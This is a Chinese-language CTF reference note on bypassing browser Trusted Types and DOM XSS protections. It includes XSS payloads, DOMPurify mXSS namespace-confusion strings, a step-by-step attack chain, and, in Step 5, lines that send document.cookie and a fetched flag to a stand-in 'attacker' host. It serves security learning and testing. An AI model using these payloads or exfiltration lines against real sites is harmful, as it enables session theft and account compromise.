---
title: 'CTF Web - Trusted Types 与 DOM XSS 绕过'
categories: ["web"]
topics:
  - 'Trusted Types 强制执行（require-trusted-types-for）覆盖的 sink 清单'
  - '策略 API、default policy 与 trusted-types 指令的允许列表'
  - 'DOMPurify 的 mXSS/命名空间混淆与 RETURN_TRUSTED_TYPE'
  - 'TT 不覆盖的注入面：location、script.textContent、DOM clobbering'
  - 'CSP 与 TT 的组合失效点及浏览器支持差异'
  - 'CTF 中的常见 gadget（jQuery/React/Vue/lit 的 innerHTML 路径）'
signals:
  - '响应头 Content-Security-Policy 含 require-trusted-types-for ''script'''
  - '响应头 Content-Security-Policy 含 trusted-types 后跟策略名列表'
  - "'控制台报 TypeError: This document requires ''TrustedHTML'' assignment'"
  - '页面 JS 调用 trustedTypes.createPolicy / getPolicyNames / defaultPolicy'
  - 'HTML 中含 <meta http-equiv="Content-Security-Policy" content="require-trusted-types-for">'
  - '安全策略报告端点收到 trusted-types-sink 类型的 violation'
load_when: '目标出现上述信号、需要判断利用路线时加载本文'
---

# CTF Web - Trusted Types 与 DOM XSS 绕过

> **适用版本**：Chrome/Edge 83+ 完整支持，Safari/Firefox 截至 2026 年仍不启用强制执行（`window.trustedTypes` 可能不存在）；DOMPurify 2.x–3.x 行为有差异
> **最后更新**：2026-12-13
> **覆盖**：TT 强制执行范围、策略与 default policy、DOMPurify mXSS、非 TT sink 绕过、CSP 组合、浏览器差异
> **参考**：W3C Trusted Types 规范、web.dev Trusted Types 指南、MDN、DOMPurify 仓库、OWASP DOM XSS 速查表

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Trusted Types 是「把字符串塞进危险 sink 会抛 TypeError」的浏览器机制，不是消毒器。它只做一件事：让 `innerHTML = 字符串` 变成 `innerHTML = TrustedHTML`。所以判断顺序永远是——先看 TT 是否真的在生效，再看强制覆盖了哪些 sink，最后找那些**根本不在 TT 管辖范围内**的注入面。

### 判读（看到 X 说明 Y）

- 看到 `Content-Security-Policy: require-trusted-types-for 'script'` 说明 TT 强制执行开启，所有受管 sink 只接受 `TrustedHTML`/`TrustedScript`/`TrustedScriptURL`。
- 看到同一条 CSP 里还有 `trusted-types default` 或 `trusted-types 'allow-duplicates'` 等关键字，说明策略名有白名单，`createPolicy` 只对列出的名字放行。
- 看到 CSP 只有 `require-trusted-types-for` 而没有 `trusted-types` 指令，说明策略名不受限，任何脚本都能 `createPolicy('任意名', ...)`，绕过门槛大幅降低。
- 看到 CSP 只出现在 `Content-Security-Policy-Report-Only` 里，说明是**观察模式**，`innerHTML = 字符串` 不会抛错，XSS 照常执行，只是上报。
- 看到控制台 `TypeError: Failed to set the 'innerHTML' property on 'Element': This document requires 'TrustedHTML' assignment`，说明该 sink 被强制，且页面没给这个 sink 包策略。
- 看到页面 JS 里 `trustedTypes.createPolicy('default', {createHTML: s => s})`，说明 default policy 是恒等函数，所有不带策略的字符串赋值都会走它——这是 CTF 里最常见的「假防护」。
- 看到 `trustedTypes.getPolicyNames()` 返回 `['default','sanitize']`，说明已有策略可复用，先读它们的 `createHTML` 实现再谈绕过。
- 看到 `DOMPurify.sanitize(...)` 的结果被直接赋给 `innerHTML` 且没有 `RETURN_TRUSTED_TYPE`，说明在 TT 下会抛错，页面必然另有一层包装（找那个包装函数）。
- 看到 `<meta http-equiv="Content-Security-Policy">` 里带 TT 指令，说明策略来自页面而非响应头，改 HTML 的注入点（如反射参数）可能直接改策略。
- 看到响应头 `Report-To`/`report-uri` 指向同域端点，说明有 violation 收集器，可利用它做「盲测」：payload 是否触发 sink 违规会在报告里体现。

### 决策（看到 X → 下一步做什么）

- TT 生效且存在恒等 default policy → 直接 `el.innerHTML = '<img src=x onerror=alert(1)>'`，不需要绕过，先验证再考虑 CSP。
- TT 生效、default policy 存在但做了正则过滤 → 读策略源码找过滤缺口（大小写、注释、属性名、命名空间），而不是猜。
- TT 生效、无 default policy → 转向非受管 sink：`location`、`element.setAttribute('href','javascript:...')`、`document.createElement('script').textContent`、DOM clobbering。
- CSP 严格（无 `unsafe-inline`、有 nonce）且 TT 生效 → 唯一的现实路径是「已有合法脚本的 gadget」，找会 `eval`/`innerHTML` 的第三方库与 JSONP。
- 目标浏览器是 Firefox/Safari → `window.trustedTypes` 不存在，TT 指令被忽略，同一 payload 直出；用 `navigator.userAgent` 或 `typeof trustedTypes` 判定。
- 只有 Report-Only → 按普通 DOM XSS 打，注意别被报告端点反查（CTF 环境无所谓，真实环境要控频）。
- 注入点在服务端渲染的 HTML（非 DOM sink） → TT 完全不管，直接测反射型 XSS，别浪费时间读策略。

### 补测清单（按序执行，命中即止）

1. `curl -sI https://target/ | grep -i content-security-policy`，记录 `require-trusted-types-for`、`trusted-types`、`script-src`。
2. 浏览器控制台执行 `typeof trustedTypes`、`trustedTypes.getPolicyNames()`、`trustedTypes.defaultPolicy`。
3. 控制台执行 `document.body.innerHTML = '<b>x</b>'`，看是否抛 TypeError（区分强制/观察模式）。
4. `document.body.insertAdjacentHTML('beforeend','<b>x</b>')` 与 `document.write` 各测一次，确认 sink 集合。
5. 找一个反射参数，把 `"><img src=x onerror=alert(1)>` 打进**服务端渲染**位置，验证 TT 是否管不到。
6. 检查 `location.hash`/`location.search` 是否被拼进 `innerHTML`（`grep -rn 'innerHTML.*location' bundle.js`）。
7. 若存在 `DOMPurify`，测 `DOMPurify.version` 与 `DOMPurify.isSupported`，记录版本以选 mXSS payload。

## 核心知识点

### 强制执行的范围：TT 管什么、不管什么

- 受管 sink（`require-trusted-types-for 'script'` 覆盖）：`Element.innerHTML`、`Element.outerHTML`、`Element.insertAdjacentHTML()`、`document.write()`、`document.writeln()`、`Range.createContextualFragment()`、`HTMLScriptElement.src`、`HTMLScriptElement.text`、`HTMLIFrameElement.srcdoc`、`eval()`、`Function()`、`setTimeout(string)`、`setInterval(string)`、`Worker()`、`importScripts()`。
- 不受管：`Node.textContent`、`setAttribute('onclick', ...)` 等属性赋值、`location.href = 'javascript:...'`、`<a href>` 的 `javascript:`、`element.style.*`、`<form action>`、`window.open('javascript:...')`。
- 关键推论：TT 只挡「把字符串变成 HTML/脚本」的入口，不挡「已经存在的 DOM 节点被属性化」；`createElement('script').textContent = code; body.append(...)` 完全不经过 TT，只看 CSP 是否放行内联脚本。
- `DOMParser.parseFromString(html, 'text/html')` 不是 TT sink（产出的文档是惰性的），但把其中节点 `importNode`/`appendChild` 到活动文档时，事件处理器属性不会重新绑定执行——这条常被误判为「绕过成功」。
- `TrustedHTML` 是对象，`String(t)` 可还原字符串；`obj.toString()`、模板字符串 `${t}` 都能取出内容，策略里若有 `return input` 就等于没防护。
- 策略 API：`trustedTypes.createPolicy(name, {createHTML, createScript, createScriptURL, createURL})`，返回值的方法接收字符串、返回对应 Trusted 类型；对象上没有的方法即不可用。
- `trustedTypes.emptyHTML`/`emptyScript` 是预置的空值，`el.innerHTML = trustedTypes.emptyHTML` 合法但无内容。
- 违规会以 `securitypolicyviolation` 事件抛出，`violatedDirective` 为 `require-trusted-types-for`，`sample` 含被拒的字符串前缀；上报端点可据此判断 payload 是否到达 sink。

```javascript
// 控制台快速判定：强制模式 vs 观察模式
try { document.body.innerHTML = '<b>x</b>'; console.log('NOT enforced'); }
catch (e) { console.log('enforced:', e.name, e.message.slice(0, 80)); }
console.log('policies', trustedTypes.getPolicyNames?.());
console.log('default', trustedTypes.defaultPolicy);
```

### 策略白名单与 default policy

- `trusted-types` 指令的取值是策略名列表；`trusted-types 'none'` 表示不允许任何 `createPolicy`，`trusted-types default` 只允许名为 `default` 的策略。
- 未声明 `trusted-types` 指令时，任意名字都能创建（`require-trusted-types-for` 单独存在不限制命名），这是绕过成本最低的配置。
- `default` 是特殊名字：任何 sink 收到**裸字符串**时，浏览器会尝试用 default policy 转换；没有 default policy 才抛 TypeError。
- 典型脚手架：`trustedTypes.createPolicy('default', {createHTML: (s) => DOMPurify.sanitize(s)})`，如果写成 `s => s` 就是恒等，等于把 TT 变成了「必须包一层」的形式要求。
- 策略一旦创建无法销毁，`getPolicyNames()` 会一直增长；页面若用「名字已存在就复用」的逻辑，攻击者可在早期注入脚本抢占同名策略（需要已有脚本执行权，实战多见于被污染的第三方 SDK）。
- `'allow-duplicates'` 关键字允许同名策略重复创建，多次 `createPolicy('default')` 不再抛错；反之没有该关键字时第二次创建会抛 `TypeError`，可用来判断页面初始化顺序。
- `createScriptURL` 若实现为「拼接 base 后返回」，`javascript:` 与 `data:` 前缀要在策略里显式拦，否则 `<script src=...>` 仍可被劫持。
- 策略里常见的不安全实现：只 `replace(/<script/gi,'')`、只 `indexOf('onerror')`、先 `unescape` 再检查、用 `new URL()` 后仍取原始字符串——这四类都能被大小写/编码/属性名/命名空间绕过。

| 配置 | 判据 | 绕过成本 |
| --- | --- | --- |
| 只有 `require-trusted-types-for` | 无 `trusted-types` 指令 | 低：自建策略 |
| `trusted-types default` + 恒等 | `getPolicyNames()` 含 `default` | 极低：直接赋值 |
| `trusted-types a b` | 只能创建 `a`/`b` | 中：找既有策略缺陷 |
| `trusted-types 'none'` | `createPolicy` 抛错 | 高：只能走非 TT sink |
| Report-Only | 赋值不抛错 | 无：等同无 TT |

### DOMPurify：RETURN_TRUSTED_TYPE 与 mXSS

- TT 下最常见的组合是 `el.innerHTML = DOMPurify.sanitize(input)`，这会抛错，因此页面必须写 `DOMPurify.sanitize(input, {RETURN_TRUSTED_TYPE: true})` 或包一层 default policy。
- `RETURN_TRUSTED_TYPE: true` 时 DOMPurify 内部调用 `trustedTypes.createPolicy('dompurify', ...)`（名字随版本），因此 `getPolicyNames()` 里出现 `dompurify` 就知道页面走的是这条路径。
- mXSS 的本质：消毒时按一种命名空间解析，序列化后再被浏览器按另一种命名空间解析，导致「消毒后的字符串」重新变成可执行节点。
- 经典命名空间混淆骨架：`<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">`，利用 MathML/HTML 解析器对 `<style>`、`<mglyph>`、注释的不同处理。
- 表单/表格上下文：`<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>`，靠解析器自动闭合差异制造二次解析。
- `SANITIZE_DOM`（默认 true）会去掉 `id`/`name` 造成的 clobbering，若关掉则 DOM clobbering 组合可用。
- `ALLOW_UNKNOWN_PROTOCOLS: true` 会放行未知协议，配合 `href`/`src` 可构造 `javascript:` 变体（DOMPurify 默认拦 `javascript:`）。
- `ADD_ATTR: ['onerror']`、`ADD_TAGS: ['style']` 这类自定义配置是明确的削弱，见到就记下来。
- 版本差异：2.x 与 3.x 对 `<template>`、SVG `<use>`、`<noscript>` 的处理不同，payload 要按 `DOMPurify.version` 选；不要拿 2.3 的 payload 打 3.0。
- `WHOLE_DOCUMENT: true` 时返回 `<html>...`，若调用方再塞进 `innerHTML`（不允许 `<html>` 的上下文），浏览器会丢弃外层标签，可能让内容以不同命名空间重解析。

### 非 TT 注入面

- 导航类：`location.href = 'javascript:alert(1)'` 在现代浏览器里对顶层导航不执行（需用户手势），但 `iframe.src`、`a.click()`、`form.action` 仍可；这是 TT 时代最常见的「绕过」。
- `element.setAttribute('href', 'javascript:...')` 不被 TT 拦，`<a>` 被点击时执行；`target="_blank"` 场景下还能配合 `window.opener`。
- 脚本注入：`document.createElement('script'); s.textContent = payload; document.body.append(s)`，TT 不管 `textContent`，能否执行只取决于 CSP 是否允许内联。
- DOM clobbering：`<form id="x"><input name="action"></form>` 让 `document.x.action` 变成节点，页面若 `location = document.x.action.value` 就形成跳转/注入；TT 无法阻止属性读取被污染。
- `iframe srcdoc` 被 TT 管，但 `iframe.src = 'data:text/html,...'` 不受管，配合 `sandbox` 缺失可执行脚本。
- `innerHTML` 的兄弟属性：`outerText`、`innerText` 会按文本处理，不执行；但把结果再塞回 `innerHTML` 就回到受管 sink，需要策略。
- `window.name`、`postMessage` 的数据在接收方常被拼进 `innerHTML`，TT 只保护拼接点，不保护数据来源；找「接收后直接赋值」的 handler。
- 客户端路由：`location.hash` 被 `router` 解析后渲染，某些框架用 `document.write` 或 `insertAdjacentHTML` 落盘，TT 在框架内部抛错的版本会被开发者用 try/catch 吞掉并回退到 `textContent`——回退路径往往有 XSS。

```javascript
// 非 TT sink 的最小验证（CSP 允许内联时）
const s = document.createElement('script');
s.textContent = 'window.__x=1;alert(document.domain)';
document.body.appendChild(s);
// 导航类（需用户手势/点击）
const a = document.createElement('a');
a.href = 'javascript:alert(document.domain)';
document.body.appendChild(a); a.click();
```

### CSP 与 TT 的组合失效点

- TT 只解决「字符串进 sink」，CSP `script-src` 解决「脚本能不能跑」，两者叠加才能防住 DOM XSS；只有 TT 没有严格 CSP 时，`script.textContent` 注入即可执行。
- 只有严格 CSP 没有 TT 时，所有 `innerHTML` 注入都还能跑（内联事件被拦，但 `<script src=同源>` 可加载），TT 补的正是这块。
- `script-src 'unsafe-inline'` 存在时 TT 的价值减半：可新建 `<script>` 节点注入；`script-src 'strict-dynamic'` + nonce 时，注入的脚本需要 nonce 才能跑，但 `strict-dynamic` 允许已信任脚本动态创建脚本，形成 gadget 链。
- `require-trusted-types-for 'script'` 不影响 `base-uri`、`object-src`、`frame-src`，`<base href>` 劫持与 `<object>` 注入仍要单独看。
- CSP 的 `trusted-types` 指令与 TT 的执行是「同一份策略」，改 meta 里的 CSP 就是改 TT 配置；反射型注入点若在 `<meta>` 之前，可整段改写。
- violation 上报中的 `sample` 会截断到 40 字符左右，可用于盲测哪些 payload 到达了 sink，但不会告诉你是否执行。

### 浏览器支持与框架 gadget

- Chrome/Edge 83+ 完整支持；Firefox 与 Safari（含 iOS）截至 2026 年仍未默认启用，`typeof trustedTypes === 'undefined'`，CSP 里的 TT 指令被忽略——同一页面在 Chrome 抛错、在 Firefox 直接执行，这是 CTF 里最常见的「环境差异」考点。
- 判定方式：`navigator.userAgent` 不可靠（可伪造），用 `'trustedTypes' in window` 与实测 sink 抛错更稳。
- jQuery：`.html()`、`$('<div>'+s+'</div>')` 内部走 `innerHTML`，TT 下抛错；jQuery 3.5+ 对 TT 有兼容处理（通过 `window.trustedTypes` 建策略），版本不同行为不同，先测 `jQuery.fn.jquery`。
- React：`dangerouslySetInnerHTML` 内部赋值 `innerHTML`，TT 下会抛错；React 18 的 `createRoot` 不改变这一点，除非应用自己包策略。
- Vue：`v-html` 走 `innerHTML`，同理；Vue 3 的 runtime 在 TT 下会报 `Failed to set the 'innerHTML'`。
- lit/LitElement：模板用 `<template>` 的 `innerHTML`，TT 下需 `lit` 的策略支持，老版本直接抛错。
- Angular：`[innerHTML]` 走 `DomSanitizer`，TT 下需要 `SecurityContext` 策略；`bypassSecurityTrustHtml` 是明确的削弱点。
- 服务端渲染（SSR）输出的 HTML 不受 TT 约束，只受 CSP 与输出编码约束；React/Vue 的 hydration 阶段若把服务端 HTML 重新解析，可能触发 TT 报错并回退。

## 攻击链与解题流程

### Step 1 确认 TT 是否真的在强制

**目的**：区分「响应头有指令」与「浏览器真的执行强制」，并列出策略名。
**命令**：
```bash
curl -sI https://target/ | grep -iE 'content-security-policy|report-to|report-uri'
# 页面内（DevTools）
# typeof trustedTypes; trustedTypes.getPolicyNames(); trustedTypes.defaultPolicy
```
**失败分支**：只有 `Report-Only` 时按普通 XSS 处理；`typeof trustedTypes === 'undefined'` 说明浏览器不支持（换 Chrome 复测，或直接打 payload）；响应头无 CSP 但页面有 `<meta>`，去 HTML 里找 meta 并确认是否在注入点之后。

### Step 2 枚举 sink 与策略实现

**目的**：找出「有策略但策略很弱」的 sink，或压根没包策略的 sink。
**命令**：
```bash
# 拉 bundle 找 sink 与 createPolicy
curl -s https://target/static/app.js -o app.js
grep -nE 'createPolicy|innerHTML|insertAdjacentHTML|srcdoc|document\.write' app.js | head -40
# 浏览器里逐个测
# el.innerHTML='<b>x</b>'; el.insertAdjacentHTML('beforeend','<b>x</b>'); document.write('<b>x</b>')
```
**失败分支**：bundle 被 sourcemap 混淆时先 `curl` 取 `.map` 还原；sink 全被策略覆盖时转 Step 3 找非 TT 面；`createPolicy` 名字不在白名单时 `getPolicyNames()` 会暴露真实名单，按名单找对应实现。

### Step 3 打非 TT sink 或恒等策略

**目的**：用最少的假设拿到执行，优先恒等策略，其次 `script.textContent`，再次导航类。
**命令**：
```javascript
// A. 恒等 default policy
document.body.innerHTML = '<img src=x onerror=alert(document.domain)>';
// B. script.textContent（需 CSP 允许内联）
const s = document.createElement('script');
s.textContent = 'alert(document.domain)'; document.body.append(s);
// C. iframe srcdoc 被管，但 data: URL 不受管
document.body.innerHTML = ''; // 受管
const f = document.createElement('iframe');
f.src = 'data:text/html,<script>alert(1)</script>'; document.body.append(f);
```
**失败分支**：A 抛错说明无恒等策略；B 被 CSP 拦（控制台 `Refused to execute inline script`）说明必须找 nonce 或 gadget；C 被 `frame-src` 拦时改 `location.href='javascript:'` + 用户手势，或找 `postMessage` 接收端的 `innerHTML`。

### Step 4 处理 DOMPurify 包装

**目的**：当唯一入口是 `DOMPurify.sanitize` 时，用 mXSS 或配置缺陷穿透。
**命令**：
```javascript
console.log(DOMPurify.version, DOMPurify.isSupported);
const out = DOMPurify.sanitize('<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">');
document.body.innerHTML = out;   // 观察是否执行
// 若页面用 RETURN_TRUSTED_TYPE，先看策略名
trustedTypes.getPolicyNames().filter(n => /purify/i.test(n));
```
**失败分支**：payload 被完全消掉时按版本换骨架（2.x 用 `<noscript>`/`<template>`，3.x 用 SVG/MathML 混合）；`RETURN_DOM`/`RETURN_DOM_FRAGMENT` 场景改打「返回的 DOM 被再次序列化」的路径；全部失败则回到 Step 2 找非 DOMPurify 的 sink。

### Step 5 落地与证据

**目的**：把执行变成可复现的 flag 读取（bot 场景下打 admin cookie）。
**命令**：
```javascript
// 打 bot：把 cookie 外带
new Image().src = 'https://attacker/?' + encodeURIComponent(document.cookie);
// 打 bot：读页面内 flag 元素
fetch('/api/flag').then(r => r.text()).then(t => location = 'https://attacker/?' + btoa(t));
```
**失败分支**：bot 的 CSP 阻断外带时改用 `location.href` 跳转（导航不受 `connect-src` 限制）；HttpOnly 拿不到 cookie 时改读 DOM 里的 flag 或调站内 API；bot 不执行 JS 时说明是静态渲染，回到服务端注入。

## 常见变体与绕过

- **恒等 default policy**：`createHTML: s => s`；判据是 `el.innerHTML='<b>x</b>'` 不抛错且节点被解析。
- **只过滤 `<script>` 的策略**：`s.replace(/<script/gi,'')`；判据是 `<img src=x onerror=alert(1)>` 原样通过。
- **大小写/编码绕过**：策略正则区分大小写但浏览器不区分；判据是 `<IMG SRC=x ONERROR=alert(1)>` 通过而小写被拦。
- **命名空间混淆 mXSS**：消毒与重解析的命名空间不一致；判据是 `sanitize` 输出里出现 `<style>`/`<mglyph>` 且浏览器重解析后可执行。
- **`script.textContent` 注入**：TT 不管文本节点；判据是 CSP 无 `unsafe-inline` 时抛 `Refused to execute inline script`，有则直接执行。
- **`javascript:` 导航**：TT 不管 `location`/`href`；判据是 `a.href='javascript:alert(1)'` 点击后执行。
- **`data:` iframe**：`srcdoc` 受管而 `src` 不受管；判据是 `iframe.src='data:text/html,<script>...'` 正常渲染。
- **report-only 误判**：指令在 `Content-Security-Policy-Report-Only` 头里；判据是赋值不抛错但上报端点收到 violation。
- **浏览器降级**：非 Chromium 内核忽略 TT；判据是 `typeof trustedTypes === 'undefined'` 时 payload 直出。
- **框架回退路径**：React/Vue 捕获 TT 异常后回退到 `textContent` 或 `dangerouslySetInnerHTML` 的另一条分支；判据是控制台有 TT 报错但页面仍渲染出 HTML。
- **第三方 SDK 抢占策略**：`allow-duplicates` 下同名策略被覆盖；判据是 `getPolicyNames()` 出现两个同名项或策略行为与源码不符。

## 工具与脚本模板

- `curl -sI https://target/ | grep -i content-security-policy`：一次拿到 TT 指令与 `script-src`，判断强制/观察模式。
- `curl -s https://target/static/app.js | grep -nE 'createPolicy|innerHTML|srcdoc'`：bundle 里定位策略与 sink。
- Chrome DevTools Console：`trustedTypes.getPolicyNames()`、`trustedTypes.defaultPolicy`、逐 sink 赋值试验，最快的手工判定。
- Burp DOM Invader：自动标记 DOM sink 并注入 canary，TT 抛错会在控制台体现，适合快速过一遍 sink 集合。
- `csp-evaluator.withgoogle.com`：粘贴 CSP 判断 `trusted-types` 配置强度与 `strict-dynamic` 风险。
- Puppeteer：脚本化验证每个 sink 在目标浏览器下的行为，可批量跑 payload 矩阵。
- `npx serve` + 本地 HTML：在无网络环境复现 TT 行为，避免依赖目标站点。
- `npm i dompurify jsdom`：本地跑 DOMPurify 版本矩阵，快速筛 mXSS 骨架。
- `acorn`/`esprima` AST 扫描：在 bundle 里找 `createPolicy` 的实参函数体，定位策略缺陷。
- `source-map` 还原：`npx source-map-cli` 或浏览器 Sources 面板，把压缩后的策略代码还原。
- `python3 -m http.server`：配合 `report-uri` 收集 violation，确认 payload 是否到达 sink。
- `mitmproxy`：改写响应头去掉 CSP/TT 做对照实验，确认「去掉防护后是否真能执行」。

最小验证脚本（依赖 `puppeteer`，逐个 sink 判定是否受管）：

```javascript
// node tt_probe.js https://target
const puppeteer = require('puppeteer');
(async () => {
  const b = await puppeteer.launch({ headless: 'new', args: ['--no-sandbox'] });
  const p = await b.newPage();
  const errs = [];
  p.on('console', m => m.type() === 'error' && errs.push(m.text()));
  await p.goto(process.argv[2], { waitUntil: 'networkidle2' });
  const info = await p.evaluate(() => {
    const out = { tt: typeof trustedTypes, policies: [] };
    try { out.policies = trustedTypes.getPolicyNames(); } catch (e) {}
    out.hasDefault = !!(trustedTypes.defaultPolicy);
    const t = (name, fn) => { try { fn(); return name + ':ok'; } catch (e) { return name + ':blocked'; } };
    const d = document.createElement('div');
    out.sinks = [
      t('innerHTML', () => { d.innerHTML = '<b>x</b>'; }),
      t('insertAdjacentHTML', () => { d.insertAdjacentHTML('beforeend', '<b>x</b>'); }),
      t('outerHTML', () => { d.outerHTML = '<b>x</b>'; }),
      t('srcdoc', () => { const f = document.createElement('iframe'); f.srcdoc = '<b>x</b>'; }),
      t('scriptText', () => { const s = document.createElement('script'); s.text = '1'; }),
    ];
    return out;
  });
  console.log(JSON.stringify(info, null, 2));
  console.log('console errors', errs.slice(0, 5));
  await b.close();
})();
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 赋值不抛错但也没执行 | 处在 Report-Only 模式，或 payload 被策略改写成文本 | 看响应头是否 `-Report-Only`；打印策略返回值的 `typeof` |
| `typeof trustedTypes` 为 undefined | 浏览器不支持（Firefox/Safari）或页面在 iframe 沙箱 | 换 Chrome 复测；确认不是目标环境差异 |
| `getPolicyNames()` 抛错 | 页面未强制 TT 时也可能存在 API，调用需 try/catch | 包 try/catch 后再判断，不要因异常断定无 TT |
| DOMPurify 输出为空 | 默认配置剥离了整段（`<style>` 内嵌） | 用 `RETURN_DOM` 看中间结果，换 mXSS 骨架 |
| payload 在本地 Chrome 执行、在目标不执行 | 目标 CSP 有 nonce/`strict-dynamic`，或 TT 策略不同 | 对齐响应头与策略名，别用默认浏览器假设 |
| `<script>` 插入无效 | 浏览器对动态插入的 `<script>` 需要 `src` 或允许内联 | 改 `textContent` + `append`，或找 gadget 加载外部脚本 |
| `javascript:` 不执行 | 顶层导航需用户手势，且被 CSP `script-src` 拦 | 改 `a.click()` 触发，或走 `iframe` 的 `data:` |
| 策略明明存在却抛 TypeError | 策略名不在 `trusted-types` 白名单 | 只能复用白名单内的策略名，或走非 TT sink |

- 验证：`el.innerHTML = '<b>x</b>'` 后 `el.firstChild.nodeName === 'B'` 才算通路；仅「不抛错」可能被策略替换成文本。
- 验证：控制台无 `TypeError` 且节点真的进入 DOM，才算绕过成立；只看到 200/无报错不算。
- 验证：`trustedTypes.getPolicyNames()` 返回的名单与页面源码里的 `createPolicy` 名字一致，才算策略枚举可信。
- 验证：mXSS 必须用「sanitize 后的字符串再赋给 innerHTML」这条完整路径跑通，直接赋原始 payload 不算绕过。
- 验证：打 bot 的 payload 要在目标浏览器实际收到外带请求（看服务端日志），而不是本地 Chrome 能弹窗。

## 进阶方向

- TT 的 sink 集合在 Chrome 各版本的增量：对比 83/100/120 的 `Trusted Types` 实现，找出后来才纳入的 sink（如 `srcdoc`、`Worker`），验证老版本的可利用面。
- `trusted-types` 指令里 `'allow-duplicates'` 的真实语义：写最小页面测同名策略创建与覆盖顺序，确认攻击者能否抢占。
- DOMPurify 3.x 的 `<template>`/`<noscript>` 处理：构造版本矩阵（2.4/3.0/3.1），产出「payload × 版本」命中表。
- `strict-dynamic` + TT 的组合：验证「已信任脚本动态创建脚本」是否能绕过 TT 对 `script.src` 的约束（`createScriptURL` 缺失时）。
- 框架回退路径：在 React 18/Vue 3 的源码里定位捕获 TT 异常的分支，验证回退到 `textContent` 时是否还有注入。
- 服务端渲染与 hydration：验证 SSR 输出的 HTML 在 hydration 时被重新解析是否会触发 TT 抛错并改变 DOM。
- `securitypolicyviolation` 的 `sample` 截断：测不同长度 payload 的上报内容，评估「靠上报盲测」的可行性边界。

## 参考来源

- W3C Trusted Types 规范：https://www.w3.org/TR/trusted-types/ （访问于 2026-12-13）
- Trusted Types 编辑器草案（最新语义）：https://w3c.github.io/webappsec-trusted-types/dist/spec/ （访问于 2026-12-13）
- web.dev Trusted Types 指南：https://web.dev/articles/trusted-types （访问于 2026-12-13）
- MDN Trusted Types API：https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API （访问于 2026-12-13）
- DOMPurify 仓库与变更记录：https://github.com/cure53/DOMPurify （访问于 2026-12-13）
- WICG Trusted Types 讨论仓库：https://github.com/WICG/trusted-types （访问于 2026-12-13）
- OWASP DOM-based XSS 防护速查表：https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html （访问于 2026-12-13）
- Google CSP Evaluator：https://csp-evaluator.withgoogle.com/ （访问于 2026-12-13）
